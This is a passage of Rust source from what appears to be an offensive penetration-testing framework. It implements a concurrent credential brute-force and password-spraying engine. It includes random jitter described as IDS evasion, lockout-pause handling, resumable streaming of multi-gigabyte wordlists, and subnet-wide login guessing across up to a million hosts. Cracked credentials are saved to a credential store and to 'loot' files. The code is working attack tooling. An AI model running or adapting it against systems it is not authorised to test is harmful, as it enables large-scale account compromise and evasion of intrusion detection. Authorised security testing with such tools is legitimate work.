                            "bruteforce resume key: read error on '{pass_path}' ({e}); keying on partial digest"
                        );
                        break;
                    }
                }
            }
            format!("{total_seen}:{}", hex_digest(&file_hasher.finalize()))
        }
        Err(e) => {
            tracing::warn!(
                "bruteforce resume key: cannot open '{pass_path}' ({e}); falling back to name+size"
            );
            "unreadable".to_string()
        }
    };
    let digest = hasher.finalize();
    format!("bf_{fname}_{content}_{}", hex_digest(&digest))
}

/// Parse combo mode from user input string.
///
/// Accepts both vocabularies in use across the codebase: the standalone
/// bruteforce modules' `linear/combo/spray` and `creds_helper`'s
/// `cartesian/paired`. `cartesian` is a synonym for `combo` (full cross-product)
/// and `paired` for `linear` (user[i] with pass[i]). Previously only
/// combo/cross/spray were recognized, so `creds_helper`'s default `cartesian`
/// silently fell through to `Linear` — a 5×1000 run did 1000 attempts instead
/// of 5000 across ~15 harness modules.
pub fn parse_combo_mode(input: &str) -> ComboMode {
    match input.trim().to_lowercase().as_str() {
        "combo" | "cross" | "cartesian" => ComboMode::Combo,
        "spray" | "password_spray" => ComboMode::Spray,
        "linear" | "paired" => ComboMode::Linear,
        _ => ComboMode::Linear,
    }
}

/// Common configuration for the bruteforce engine.
#[derive(Clone)]
pub struct BruteforceConfig {
    pub target: String,
    pub port: u16,
    pub concurrency: usize,
    pub stop_on_success: bool,
    pub verbose: bool,
    pub delay_ms: u64,
    /// Random jitter added to delay_ms (0..jitter_ms) for IDS evasion.
    pub jitter_ms: u64,
    pub max_retries: usize,
    pub service_name: &'static str,
    pub source_module: &'static str,
}

/// Results from a bruteforce run.
pub struct BruteforceResult {
    /// Successful credentials: (display_addr, username, password).
    pub found: Vec<(String, String, String)>,
    /// Errored attempts: (display_addr, username, password, error_message).
    pub errors: Vec<(String, String, String, String)>,
}

impl BruteforceResult {
    /// Print found credentials to console.
    pub fn print_found(&self) {
        if self.found.is_empty() {
            crate::mprintln!("{}", "[-] No credentials found.".yellow());
        } else {
            crate::mprintln!(
                "{}",
                format!("[+] Found {} valid credential(s):", self.found.len())
                    .green()
                    .bold()
            );
            for (host, user, pass) in &self.found {
                crate::mprintln!("  {} {}  {}:{}", "✓".green(), host, user, pass);
            }
        }
    }

    /// Save found credentials to file with restricted permissions (0o600).
    pub fn save_to_file(&self, path: &str) -> Result<()> {
        if self.found.is_empty() {
            return Ok(());
        }
        let file_path = crate::utils::get_filename_in_current_dir(path);
        use std::os::unix::fs::OpenOptionsExt;
        let mut opts = std::fs::OpenOptions::new();
        opts.write(true).create(true).truncate(true).mode(0o600);
        match opts.open(&file_path) {
            Ok(mut file) => {
                use std::io::Write;
                // Surface write failures instead of printing a success line:
                // a credential file that silently came up short is the worst
                // outcome — the operator believes the loot was persisted.
                let mut write_errors: Vec<String> = Vec::new();
                for (host, user, pass) in &self.found {
                    if let Err(e) = writeln!(file, "{}:{}:{}", host, user, pass) {
                        write_errors.push(format!("{host}: {e}"));
                    }
                }
                // `mode(0o600)` only applies at CREATE time: a file that already
                // existed as 0644 (umask default) keeps those permissions, so
                // the harvested credentials stay world-readable. Tighten it
                // explicitly on every save.
                #[cfg(unix)]
                if let Err(e) = file
                    .set_permissions(std::os::unix::fs::PermissionsExt::from_mode(0o600))
                {
                    crate::meprintln!(
                        "[!] Could not tighten permissions on '{}': {}",
                        file_path.display(),
                        e
                    );
                }
                if write_errors.is_empty() {
                    crate::mprintln!("[+] Results saved to '{}'", file_path.display());
                } else {
                    crate::meprintln!(
                        "[!] {} of {} credential line(s) failed to write to '{}': first error: {}",
                        write_errors.len(),
                        self.found.len(),
                        file_path.display(),
                        write_errors.first().map(|s| s.as_str()).unwrap_or("unknown")
                    );
                    anyhow::bail!(
                        "failed to write {} credential line(s) to '{}'",
                        write_errors.len(),
                        file_path.display()
                    );
                }
            }
            Err(e) => {
                crate::meprintln!("[!] Could not write to '{}': {}", file_path.display(), e);
                anyhow::bail!("could not open '{}' for writing: {e}", file_path.display());
            }
        }
        Ok(())
    }
}

/// Shared list of successful credentials: (host, username, password).
type BruteforceFoundList = Arc<Mutex<Vec<(String, String, String)>>>;
/// Shared list of errors: (host, username, password, error_message).
type BruteforceErrorList = Arc<Mutex<Vec<(String, String, String, String)>>>;

/// Run the generic bruteforce engine against a single target.
///
/// The `try_login` closure receives `(target, port, username, password)` and
/// returns a `LoginResult`. It captures any protocol-specific state (timeouts,
/// TLS flags, etc.) by move.
///
/// Handles: concurrency limiting, progress reporting, retry with backoff,
/// lockout detection, credential storage, and result collection.
pub async fn run_bruteforce<F, Fut>(
    config: &BruteforceConfig,
    combos: Vec<(String, String)>,
    try_login: F,
) -> Result<BruteforceResult>
where
    F: Fn(String, u16, String, String) -> Fut + Send + Sync + 'static + Clone,
    Fut: Future<Output = LoginResult> + Send,
{
    run_bruteforce_with_abort(config, combos, try_login, Arc::new(AtomicBool::new(false))).await
}

/// Like [`run_bruteforce`] but with a caller-supplied `abort` flag so a
/// multi-batch driver (the streaming path) can give up ACROSS batches: when the
/// engine trips `abort` (host blocking/dead, no success), the driver stops
/// feeding it the rest of the wordlist instead of re-pausing every batch.
pub async fn run_bruteforce_with_abort<F, Fut>(
    config: &BruteforceConfig,
    combos: Vec<(String, String)>,
    try_login: F,
    abort: Arc<AtomicBool>,
) -> Result<BruteforceResult>
where
    F: Fn(String, u16, String, String) -> Fut + Send + Sync + 'static + Clone,
    Fut: Future<Output = LoginResult> + Send,
{
    // Deduplicate combos preserving order
    let combos = {
        let mut seen = std::collections::HashSet::new();
        let mut deduped = combos;
        deduped.retain(|combo| seen.insert(combo.clone()));
        deduped
    };

    let total = combos.len();
    if total == 0 {
        anyhow::bail!("No credential combinations to test");
    }

    let display_addr = format!("{}:{}", config.target, config.port);
    crate::mprintln!("\n[*] Starting brute-force on {}", display_addr);
    crate::mprintln!("{}", format!("[*] Total attempts: {}", total).cyan());
    crate::mprintln!();

    let stats = Arc::new(BruteforceStats::new());
    stats.set_total(total as u64);
    let found: BruteforceFoundList = Arc::new(Mutex::new(Vec::new()));
    let errors: BruteforceErrorList = Arc::new(Mutex::new(Vec::new()));
    let stop = Arc::new(AtomicBool::new(false));
    let paused = Arc::new(AtomicBool::new(false));
    // Medusa-style "give up on this host": `abort` (caller-supplied) is set when
    // repeated lockout pauses make no progress. Unlike `stop` (gated on
    // stop_on_success), `abort` always halts the run so a dead/blocking host
    // can't grind the whole wordlist — and the streaming driver reuses the same
    // flag across batches.
    let lockout_pauses = Arc::new(AtomicU64::new(0));
    // Stop granularity (host / per-user / find-all). `found_users` backs per-user
    // mode: once a username's password is found, further attempts for that user
    // are skipped while other users keep going.
    let stop_mode = resolve_stop_mode(config.stop_on_success);
    let found_users: Arc<Mutex<std::collections::HashSet<String>>> =
        Arc::new(Mutex::new(std::collections::HashSet::new()));
    let semaphore = Arc::new(Semaphore::new(
        config.concurrency.clamp(1, Semaphore::MAX_PERMITS),
    ));

    // Progress reporter
    let stats_p = stats.clone();
    let stop_p = stop.clone();
    let progress_handle = tokio::spawn(async move {
        loop {
            if stop_p.load(Ordering::Relaxed) {
                break;
            }
            stats_p.print_progress();
            tokio::time::sleep(Duration::from_secs(2)).await;
        }
    });

    let mut tasks = FuturesUnordered::new();

    for (user, pass) in combos {
        if abort.load(Ordering::Relaxed) {
            break;
        }
        if stop_mode == StopMode::Host && stop.load(Ordering::Relaxed) {
            break;
        }

        // 4.22: the lockout pause must also gate the DISPATCH loop. The pause
        // flag was only consulted by workers that had already started, so the
        // driver kept spawning (and the semaphore kept admitting) fresh
        // attempts throughout the 30 s pause — exactly the burst the pause is
        // supposed to suppress. Park here until the pause clears before
        // taking a permit, so no new attempt can start while paused.
        while paused.load(Ordering::Acquire) {
            if abort.load(Ordering::Relaxed) {
                break;
            }
            tokio::time::sleep(Duration::from_millis(500)).await;
        }
        if abort.load(Ordering::Relaxed) {
            break;
        }

        // Acquire the permit BEFORE tokio::spawn so the spawn rate is gated by
        // concurrency, not just runtime parallelism. Otherwise a 100M-combo
        // wordlist would materialize 100M task structs immediately.
        let permit = match semaphore.clone().acquire_owned().await {
            Ok(p) => p,
            Err(e) => {
                tracing::debug!("bruteforce semaphore closed, stopping: {e}");
                break;
            }
        };

        let target = config.target.clone();
        let port = config.port;
        let display = display_addr.clone();
        let service = config.service_name;
        let source = config.source_module;
        let found_c = found.clone();
        let errors_c = errors.clone();
        let stop_c = stop.clone();
        let paused_c = paused.clone();
        let abort_c = abort.clone();
        let lockout_pauses_c = lockout_pauses.clone();
        let stats_c = stats.clone();
        let try_login_c = try_login.clone();
        let verbose = config.verbose;
        let found_users_c = found_users.clone();
        let max_retries = config.max_retries;
        let delay_ms = config.delay_ms;
        let jitter_ms = config.jitter_ms;

        // Re-establish the parent task-locals inside the worker via the shared
        // scoped-spawn helper (tokio::spawn does NOT inherit them), so a
        // bruteforce running as a background job or under an API request keeps
        // per-attempt output in the captured buffer instead of leaking it to
        // the real stdout / process-global spool.
        tasks.push(crate::utils::spawn::spawn_scoped(async move {
            let _permit = permit;
            let __body = async move {
            if abort_c.load(Ordering::Relaxed) { return; }
            if stop_mode == StopMode::Host && stop_c.load(Ordering::Relaxed) { return; }
            // Per-user mode: skip a username once its password has been found.
            if stop_mode == StopMode::User && found_users_c.lock().await.contains(&user) { return; }

            let mut retries = 0usize;
            loop {
                // 4.22: re-check the pause at the TOP of every iteration, not
                // just once at worker start. A retrying worker used to `continue`
                // straight back into `try_login` with no pause check, so a
                // single connection-erroring credential kept hammering the
                // host through the entire 30 s lockout pause. Parking here
                // also means the in-flight worker stops as soon as the pause
                // is raised instead of finishing its current (retrying)
                // sequence first.
                while paused_c.load(Ordering::Acquire) {
                    if abort_c.load(Ordering::Relaxed) {
                        return;
                    }
                    tokio::time::sleep(Duration::from_millis(500)).await;
                }
                let result = try_login_c(target.clone(), port, user.clone(), pass.clone()).await;

                match result {
                    LoginResult::Success => {
                        crate::mprintln!("\r{}", format!("[+] {} -> {}:{}", display, user, pass).green().bold());
                        if crate::cred_store::store_credential(crate::cred_store::NewCred {
                            host: &target, port, service, username: &user, secret: &pass,
                            cred_type: crate::cred_store::CredType::Password,
                            source_module: source,
                        }).await.is_none() {
                            eprintln!("[!] Failed to store credential for {}:{}@{}", user, pass, target);
                        }
                        found_c.lock().await.push((display.clone(), user.clone(), pass.clone()));
                        stats_c.record_success();
                        match stop_mode {
                            // Stop the whole host on the first valid credential.
                            StopMode::Host => stop_c.store(true, Ordering::Relaxed),
                            // Remember this user so other workers skip it, but keep
                            // testing the remaining usernames.
                            StopMode::User => {
                                found_users_c.lock().await.insert(user.clone());
                            }
                            // Find-all: keep going.
                            StopMode::All => {}
                        }
                        break;
                    }
                    LoginResult::AuthFailed => {
                        stats_c.record_failure();
                        if verbose {
                            crate::mprintln!("\r{}", format!("[-] {} -> {}:{}", display, user, pass).dimmed());
                        }
                        break;
                    }
                    LoginResult::Error { message, retryable } => {
                        if retryable && retries < max_retries {
                            retries += 1;
                            stats_c.record_retry();
                            if verbose {
                                crate::mprintln!("\r{}", format!(
                                    "[!] {} -> {}:{} retry {}/{} - {}",
                                    display, user, pass, retries, max_retries, message
                                ).yellow());
                            }
                            tokio::time::sleep(backoff_delay(500, (retries - 1) as u32, 8)).await;
                            continue;
                        }
                        stats_c.record_error(message.clone()).await;
                        if stats_c.is_lockout_likely(10) && !paused_c.swap(true, Ordering::AcqRel) {
                            let pauses = lockout_pauses_c.fetch_add(1, Ordering::Relaxed) + 1;
                            // Give up (medusa-style) once repeated pauses make no
                            // progress: a dead host / wrong protocol / hard block
                            // shouldn't pause-and-grind the whole wordlist forever.
                            if pauses >= MAX_LOCKOUT_PAUSES && found_c.lock().await.is_empty() {
                                crate::meprintln!(
                                    "\n{}",
                                    format!(
                                        "[!] Giving up on {} — {} lockout pauses, no success (host blocking/down?)",
                                        display, pauses
                                    ).red().bold()
                                );
                                abort_c.store(true, Ordering::Relaxed);
                                paused_c.store(false, Ordering::Release);
                                break;
                            }
                            crate::meprintln!(
                                "\n{}",
                                format!(
                                    "[!] WARNING: 10+ consecutive errors — possible rate limiting. Pausing 30s... (pause {}/{})",
                                    pauses, MAX_LOCKOUT_PAUSES
                                ).red().bold()
                            );
                            tokio::time::sleep(Duration::from_secs(30)).await;
                            stats_c.consecutive_errors.store(0, Ordering::Relaxed);
                            paused_c.store(false, Ordering::Release);
                        }
                        errors_c.lock().await.push((display.clone(), user.clone(), pass.clone(), message.clone()));
                        if verbose {
                            crate::mprintln!("\r{}", format!("[?] {} -> {}:{} error: {}", display, user, pass, message).yellow());
                        }
                        break;
                    }
                }
            }

            if delay_ms > 0 || jitter_ms > 0 {
                let jitter = if jitter_ms > 0 {
                    rand::rng().random_range(0..=jitter_ms)
                } else { 0 };
                // `delay_ms + jitter` overflowed for delay_ms near u64::MAX and
                // panic'd in debug / wrapped in release; the cap is `u64::MAX`
                // ms anyway, so saturate.
                tokio::time::sleep(Duration::from_millis(delay_ms.saturating_add(jitter)))
                    .await;
            }
            };
            __body.await
        }));
    }

    // Wait for remaining tasks
    while let Some(res) = tasks.next().await {
        if let Err(e) = res {
            crate::meprintln!("[!] Task join error: {}", e);
        }
    }

    stop.store(true, Ordering::Relaxed);
    if let Err(e) = progress_handle.await {
        eprintln!("[!] Task join failed: {}", e);
    }
    stats.print_final().await;

    let found_creds = found.lock().await.clone();
    let error_list = errors.lock().await.clone();

    Ok(BruteforceResult {
        found: found_creds,
        errors: error_list,
    })
}

/// Run bruteforce with streaming wordlist support.
/// If the password wordlist file exceeds `STREAMING_THRESHOLD`, combos are
/// generated and processed in batches rather than materializing the full cross
/// product in memory (and without tripping the 100 MB `load_lines` hard cap).
/// For normal-sized wordlists, falls back to the standard `run_bruteforce`.
pub async fn run_bruteforce_streaming<F, Fut>(
    config: &BruteforceConfig,
    usernames: Vec<String>,
    password_file: Option<&str>,
    passwords: Vec<String>,
    mode: ComboMode,
    extra_combos: Vec<(String, String)>,
    try_login: F,
) -> Result<BruteforceResult>
where
    F: Fn(String, u16, String, String) -> Fut + Send + Sync + 'static + Clone,
    Fut: Future<Output = LoginResult> + Send,
{
    let needs_streaming = password_file
        .map(|p| crate::utils::file_size(p) > crate::utils::STREAMING_THRESHOLD)
        .unwrap_or(false);

    if !needs_streaming {
        let mut combos = generate_combos_mode(&usernames, &passwords, mode);
        combos.extend(extra_combos);
        return run_bruteforce(config, combos, try_login).await;
    }

    let pass_path = match password_file {
        Some(p) => p,
        None => {
            return run_bruteforce(
                config,
                generate_combos_mode(&usernames, &passwords, mode),
                try_login,
            )
            .await;
        }
    };
    crate::mprintln!(
        "{}",
        format!(
            "[*] Large wordlist detected ({:.0} MB), using streaming mode",
            crate::utils::file_size(pass_path) as f64 / (1024.0 * 1024.0)
        )
        .cyan()
    );

    let mut aggregate = BruteforceResult {
        found: Vec::new(),
        errors: Vec::new(),
    };

    const BATCH_SIZE: usize = 500_000;
    let config_ref = config;
    let mode_val = mode;
    let try_login_ref = &try_login;

    // Stream batches through a channel instead of collecting all into memory
    let (batch_tx, mut batch_rx) = tokio::sync::mpsc::channel::<Vec<String>>(2);

    let pass_path_owned = pass_path.to_string();
    let reader_handle = tokio::task::spawn_blocking(move || {
        // `_until`: stop reading the moment the receiver is gone. With the old
        // `load_lines_batched` an early return from the loop below (e.g. stop on
        // first success) dropped the receiver but the reader kept scanning the
        // whole multi-GB file, firing a failed `blocking_send` per batch.
        crate::utils::load_lines_batched_until(&pass_path_owned, BATCH_SIZE, |batch| match batch_tx
            .blocking_send(batch)
        {
            Ok(()) => true,
            Err(e) => {
                tracing::warn!("Batch send failed (receiver dropped?): {}", e);
                false
            }
        })
    });

    // Shared across batches so a host the engine gives up on (medusa-style) is
    // not re-attempted batch after batch — the give-up propagates the whole run.
    let abort = Arc::new(AtomicBool::new(false));
    // Honour the stop mode for the cross-batch early-out: only Host mode stops
    // streaming after the first success; user/all modes keep streaming.
    let stop_after_first = resolve_stop_mode(config_ref.stop_on_success) == StopMode::Host;

    // Optional batch-level resume (`setg bruteforce_resume y`): skip the batches
    // a prior interrupted run already completed. The reader still streams every
    // batch in order (the file is read sequentially); we just don't re-attempt
    // batches at or below the recorded high-water index.
    let resume_key = if bruteforce_resume_enabled() {
        Some(bruteforce_resume_key(
            config_ref.target.as_str(),
            config_ref.port,
            pass_path,
            mode_val,
            &usernames,
            config_ref,
        ))
    } else {
        None
    };
    let resume_from = match &resume_key {
        Some(k) => crate::checkpoint::read_bruteforce_marker(k).await,
        None => 0,
    };
    if resume_from > 0 {
        crate::mprintln!(
            "{}",
            format!(
                "[*] Resuming streamed bruteforce of {} from batch {} (setg bruteforce_resume)",
                config_ref.target,
                resume_from + 1
            )
            .cyan()
        );
    }

    let mut batch_idx = 0usize;
    while let Some(pass_batch) = batch_rx.recv().await {
        batch_idx += 1;
        if batch_idx <= resume_from {
            // Already attempted in a prior run — skip without re-trying.
            continue;
        }
        // 4.26: a single 500k-password batch crossed with a multi-thousand-user
        // list materialised millions of CLONED (String, String) pairs in one
        // `generate_combos_mode` Vec — i.e. exactly the memory blow-up the
        // streaming path exists to avoid. Slice each password batch into
        // sub-chunks that bound the materialised combo count, and process the
        // sub-chunks sequentially so only one bounded Vec is live at a time.
        // The abort/stop checks move inside the sub-chunk loop so a host the
        // engine gives up on stops mid-batch instead of at the batch edge.
        let sub_chunk = MAX_COMBOS / usernames.len().max(1);
        let sub_chunk = sub_chunk.clamp(1_000, 50_000);
        let mut processed = 0usize;
        while processed < pass_batch.len() {
            if abort.load(Ordering::Relaxed) {
                break;
            }
            if stop_after_first && !aggregate.found.is_empty() {
                break;
            }
            let end = (processed + sub_chunk).min(pass_batch.len());
            crate::mprintln!(
                "{}",
                format!(
                    "[*] Processing batch {} ({}/{} passwords)",
                    batch_idx, end, pass_batch.len()
                )
                .cyan()
            );
            let combos = generate_combos_mode(&usernames, &pass_batch[processed..end], mode_val);
            processed = end;
            let result =
                run_bruteforce_with_abort(config_ref, combos, try_login_ref.clone(), abort.clone())
                    .await?;
            aggregate.found.extend(result.found);
            aggregate.errors.extend(result.errors);
        }
        if abort.load(Ordering::Relaxed) {
            crate::mprintln!(
                "{}",
                format!(
                    "[!] Stopping streamed bruteforce of {} — host gave up (no progress)",
                    config_ref.target
                )
                .yellow()
            );
            break;
        }
        // Batch fully attempted — record it so an interrupted run resumes here.
        if let Some(k) = &resume_key {
            crate::checkpoint::write_bruteforce_marker(k, batch_idx).await;
        }
        if stop_after_first && !aggregate.found.is_empty() {
            // Host is done — drop the marker so a later run starts fresh.
            if let Some(k) = &resume_key {
                crate::checkpoint::clear_bruteforce_marker(k).await;
            }
            return Ok(aggregate);
        }
    }

    // The reader task is a `spawn_blocking` worker parked inside
    // `blocking_send` on a BOUNDED channel (capacity 2). `break` above leaves
    // `batch_rx` alive, so that send never fails and the reader never
    // completes — and the `await` below then hangs forever on the
    // "host gave up" path, past the point where the operator has already been
    // told the run stopped. Dropping the receiver is the documented handshake
    // `load_lines_batched_until` uses to notice the consumer is gone, so the
    // send returns `Err`, the reader unwinds, and this await terminates.
    // (The `return Ok(aggregate)` path above is unaffected: it dropped the
    // receiver on return, which is why only the abort path deadlocked.)
    drop(batch_rx);
    reader_handle
        .await
        .context("batch reader task panicked")??;

    if !extra_combos.is_empty() && !abort.load(Ordering::Relaxed) {
        crate::mprintln!(
            "{}",
            format!(
                "[*] Processing {} extra combos from credential file",
                extra_combos.len()
            )
            .cyan()
        );
        let result = run_bruteforce_with_abort(
            config_ref,
            extra_combos,
            try_login_ref.clone(),
            abort.clone(),
        )
        .await?;
        aggregate.found.extend(result.found);
        aggregate.errors.extend(result.errors);
    }

    // Clean completion (not aborted): the wordlist is exhausted, so drop the
    // resume marker — a fresh run should start from the top.
    if !abort.load(Ordering::Relaxed)
        && let Some(k) = &resume_key
    {
        crate::checkpoint::clear_bruteforce_marker(k).await;
    }

    Ok(aggregate)
}

// ============================================================
// GENERIC SUBNET BRUTEFORCE ENGINE
// ============================================================

/// Configuration for subnet-mode bruteforce scanning.
#[derive(Clone)]
pub struct SubnetScanConfig {
    pub concurrency: usize,
    pub verbose: bool,
    pub output_file: String,
    pub service_name: &'static str,
    /// Random jitter added to delay between attempts (0..jitter_ms).
    pub jitter_ms: u64,
    pub source_module: &'static str,
    /// Skip the TCP port pre-check before attempting credentials.
    /// Set to `true` for UDP-based protocols (SNMP, L2TP) where a TCP
    /// connect would always fail.
    pub skip_tcp_check: bool,
    /// Optional CWD-relative checkpoint file (no path separators allowed).
    /// When set, IPs already marked in the file are skipped, and successfully
    /// processed IPs are appended on completion. Enables resume across runs.
    pub state_file: Option<String>,
}

/// Run bruteforce against all IPs in a CIDR subnet.
///
/// For each IP: optionally checks TCP connectivity (skipped when
/// `config.skip_tcp_check` is true for UDP protocols), then iterates all
/// credential pairs using the `try_login` closure. Stops per-host on first
/// success or fatal error.
pub async fn run_subnet_bruteforce<F, Fut>(
    target: &str,
    port: u16,
    usernames: Vec<String>,
    passwords: Vec<String>,
    config: &SubnetScanConfig,
    try_login: F,
) -> Result<Vec<(String, String, String)>>
where
    F: Fn(IpAddr, u16, String, String) -> Fut + Send + Sync + 'static + Clone,
    Fut: Future<Output = LoginResult> + Send,
{
    let network = parse_subnet(target)?;
    let mut count = subnet_host_count(&network);
    // 4.25: a subnet bruteforce had no effective host cap — a `::/0` / `/1`-ish
    // IPv6 target enumerates 2^128 addresses and the loop simply iterated
    // forever, holding concurrency permits and appending to the state file.
    // Enforce a host cap (default 1 000 000, overridable via
    // `setg bruteforce_host_cap`) and stop at the cap with a loud message
    // rather than pretending the subnet was fully scanned.
    let host_cap = subnet_host_cap();
    if count > host_cap {
        crate::mprintln!(
            "{}",
            format!(
                "[!] Subnet {} has {} hosts — capping the run at {} hosts (raise with `setg bruteforce_host_cap`).",
                target, count, host_cap
            )
            .yellow()
            .bold()
        );
        count = host_cap;
    }
    if count > 1_000_000 {
        crate::mprintln!(
            "{}",
            format!(
                "[!] Large subnet: {} ({} hosts) — this will take a while. Ctrl+C to stop.",
                target, count
            )
            .yellow()
            .bold()
        );
    }
    crate::mprintln!(
        "{}",
        format!("[*] Subnet {} — {} hosts to scan", target, count).cyan()
    );

    let semaphore = Arc::new(Semaphore::new(
        config.concurrency.clamp(1, Semaphore::MAX_PERMITS),
    ));
    let stats_checked = Arc::new(AtomicUsize::new(0));
    let stats_found = Arc::new(AtomicUsize::new(0));
    // Collect discovered (host, user, pass) hits so the caller can surface them
    // as Findings instead of them being silently dropped (only printed/stored).
    let found_hits: BruteforceFoundList = Arc::new(Mutex::new(Vec::new()));
    let creds_pkg = Arc::new((usernames, passwords));
    let total = count;
    let service: &'static str = config.service_name;
    let source: &'static str = config.source_module;

    // Progress reporter
    let s_checked = stats_checked.clone();
    let s_found = stats_found.clone();
    let progress_stop = Arc::new(AtomicBool::new(false));
    let stop_flag = progress_stop.clone();
    let progress_handle = tokio::spawn(async move {
        loop {
            tokio::time::sleep(Duration::from_secs(5)).await;
            if stop_flag.load(Ordering::Relaxed) {
                break;
            }
            crate::mprintln!(
                "[*] Status: {}/{} IPs scanned, {} valid credentials found",
                s_checked.load(Ordering::Relaxed),
                total,
                s_found.load(Ordering::Relaxed).to_string().green().bold()
            );
        }
    });

    // Bounded channel for serialized file writes
    let (tx, mut rx) = mpsc::channel::<String>(1024);
    let out = config.output_file.clone();
    let writer_handle = tokio::spawn(async move {
        // This file receives plaintext credentials ("ip:port:user:pass"), so it
        // must NOT be world-readable. Without an explicit mode the file is
        // created 0644 (& ~umask), which leaks every harvested credential to
        // any local user. Every other credential sink in the codebase
        // (cred_store, loot, export) sets 0600 — this was the odd one out.
        let mut opts = OpenOptions::new();
        opts.create(true).append(true);
        opts.mode(0o600);
        let file = opts.open(&out).await;
        match file {
            Ok(mut f) => {
                while let Some(line) = rx.recv().await {
                    if let Err(e) = f.write_all(line.as_bytes()).await {
                        eprintln!("[!] Write failed: {}", e);
                    }
                }
            }
            Err(e) => {
                crate::meprintln!("[!] Cannot open output file '{}': {}", out, e);
                while rx.recv().await.is_some() {}
            }
        }
    });

    let state_file = config.state_file.clone();
    // Validate the resume state file ONCE, before any host is examined: a
    // name that fails validation must abort the scan with a clear error
    // instead of silently marking every IP "not checked" (which is what the
    // old per-IP `is_ip_checked` fallback did).
    if let Some(ref sf) = state_file {
        validate_state_file_name(sf)?;
    }
    let mut joinset = JoinSet::new();
    let mut hosts_attempted: u128 = 0;
    for ip in network.iter() {
        // 4.25 (cap): stop scheduling once the host cap is reached. The
        // iterator is lazy (O(1) memory) so `break` is the only thing that
        // bounds the work — without this, an IPv6 /0..::/16 target enumerates
        // 2^112+ hosts.
        if hosts_attempted >= host_cap as u128 {
            crate::mprintln!(
                "{}",
                format!(
                    "[!] Reached the {}-host cap — stopping the subnet scan ({} remaining hosts not scanned).",
                    host_cap,
                    count.saturating_sub(hosts_attempted)
                )
                .yellow()
                .bold()
            );
            break;
        }
        // 4.25 (cancellation): honour the run's CancellationToken (job kill /
        // Ctrl+C) instead of iterating to the end of the subnet after the
        // operator asked the scan to stop.
        if crate::context::is_cancelled() {
            crate::mprintln!(
                "{}",
                "[*] Subnet scan cancelled — stopping before scheduling more hosts."
                    .yellow()
            );
            break;
        }
        hosts_attempted += 1;
        // Resume support: skip IPs already recorded in the checkpoint file.
        if let Some(ref sf_name) = state_file
            && is_ip_checked(&ip, sf_name).await?
        {
            stats_checked.fetch_add(1, Ordering::Relaxed);
            continue;
        }
        let permit = semaphore
            .clone()
            .acquire_owned()
            .await
            .context("Semaphore")?;
        let cp = creds_pkg.clone();
        let sc = stats_checked.clone();
        let sf = stats_found.clone();
        let hits_c = found_hits.clone();
        let tx = tx.clone();
        let try_login = try_login.clone();
        let verbose = config.verbose;
        let skip_tcp = config.skip_tcp_check;
        let jitter_ms = config.jitter_ms;
        let state_file_task = state_file.clone();

        // Re-establish the parent task-locals via the shared scoped-spawn helper
        // (tokio::spawn drops them) so per-host output is captured when the
        // subnet bruteforce runs as a background job / API request.
        crate::utils::spawn::spawn_scoped_joinset(&mut joinset, async move {
            let __body = async move {
                // Quick TCP port check (skipped for UDP protocols).
                // Uses the helper so source-port (`setg src_port`) is honoured.
                if !skip_tcp {
                    let sa = SocketAddr::new(ip, port);
                    if let Err(e) =
                        crate::utils::network::tcp_connect_addr(sa, Duration::from_millis(3000))
                            .await
                    {
                        tracing::trace!("Pre-check TCP connect to {} failed: {}", sa, e);
                        sc.fetch_add(1, Ordering::Relaxed);
                        if let Some(ref sf_name) = state_file_task {
                            mark_ip_checked(&ip, sf_name).await;
                        }
                        drop(permit);
                        return;
                    }
                }

                // Track consecutive transient errors per host. A single
                // connection-refused/timeout/reset on one credential is often
                // transient (momentary packet loss, server hiccup, rate-limit
                // blip) and must NOT abandon every remaining credential for the
                // host. We only give up after a run of consecutive errors —
                // matching the lockout threshold used by `run_bruteforce`.
                const HOST_ERROR_THRESHOLD: u32 = 10;
                let mut consecutive_errors: u32 = 0;

                let (users, passes) = &*cp;
                'outer: for user in users {
                    for pass in passes {
                        if jitter_ms > 0 {
                            let jitter = rand::rng().random_range(0..=jitter_ms);
                            tokio::time::sleep(Duration::from_millis(jitter)).await;
                        }
                        let result = try_login(ip, port, user.clone(), pass.clone()).await;
                        match result {
                            LoginResult::Success => {
                                let msg = format!("{}:{}:{}:{}", ip, port, user, pass);
                                crate::mprintln!(
                                    "\r{}",
                                    format!("[+] FOUND: {}", msg).green().bold()
                                );
                                if crate::cred_store::store_credential(crate::cred_store::NewCred {
                                    host: &ip.to_string(),
                                    port,
                                    service,
                                    username: user,
                                    secret: pass,
                                    cred_type: crate::cred_store::CredType::Password,
                                    source_module: source,
                                })
                                .await
                                .is_none()
                                {
                                    eprintln!("[!] Failed to store credential for {}:{}", user, ip);
                                }
                                if let Err(e) = tx.send(format!("{}\n", msg)).await {
                                    eprintln!("[!] Channel send failed: {}", e);
                                }
                                hits_c.lock().await.push((
                                    ip.to_string(),
                                    user.clone(),
                                    pass.clone(),
                                ));
                                sf.fetch_add(1, Ordering::Relaxed);
                                break 'outer;
                            }
                            LoginResult::AuthFailed => {
                                // A definitive auth response means the host is
                                // reachable and responsive — clear the transient
                                // error streak.
                                consecutive_errors = 0;
                                if verbose {
                                    crate::mprintln!(
                                        "\r{}",
                                        format!("[-] {}:{} -> {}:{}", ip, port, user, pass)
                                            .dimmed()
                                    );
                                }
                            }
                            LoginResult::Error { message, .. } => {
                                // Don't abandon the host on a single transient
                                // error. Count consecutive errors and only give up
                                // once we've seen a sustained run of them (the host
                                // is genuinely unreachable / down), matching how
                                // `run_bruteforce` treats consecutive errors.
                                consecutive_errors = consecutive_errors.saturating_add(1);
                                if verbose {
                                    crate::mprintln!(
                                        "\r{}",
                                        format!(
                                            "[?] {}:{} -> {}:{} error: {}",
                                            ip, port, user, pass, message
                                        )
                                        .yellow()
                                    );
                                }
                                if consecutive_errors >= HOST_ERROR_THRESHOLD {
                                    if verbose {
                                        crate::mprintln!(
                                        "\r{}",
                                        format!(
                                            "[!] {}:{} -> {} consecutive errors, abandoning host",
                                            ip, port, consecutive_errors
                                        )
                                        .yellow()
                                    );
                                    }
                                    break 'outer; // host genuinely unreachable, skip
                                }
                            }
                        }
                    }
                }
                sc.fetch_add(1, Ordering::Relaxed);
                if let Some(ref sf_name) = state_file_task {
                    mark_ip_checked(&ip, sf_name).await;
                }
                drop(permit);
            };
            __body.await
        });
    }

    // Drain barrier: wait until all in-flight tasks release their permits.
    // Use the same `.max(1)` as the Semaphore creation to stay consistent,
    // and cap to u32::MAX to avoid truncation on exotic configs.
    let drain_permits = (config.concurrency.max(1)).min(u32::MAX as usize) as u32;
    let drain = semaphore
        .acquire_many(drain_permits)
        .await
        .context("Semaphore closed")?;
    drop(drain);

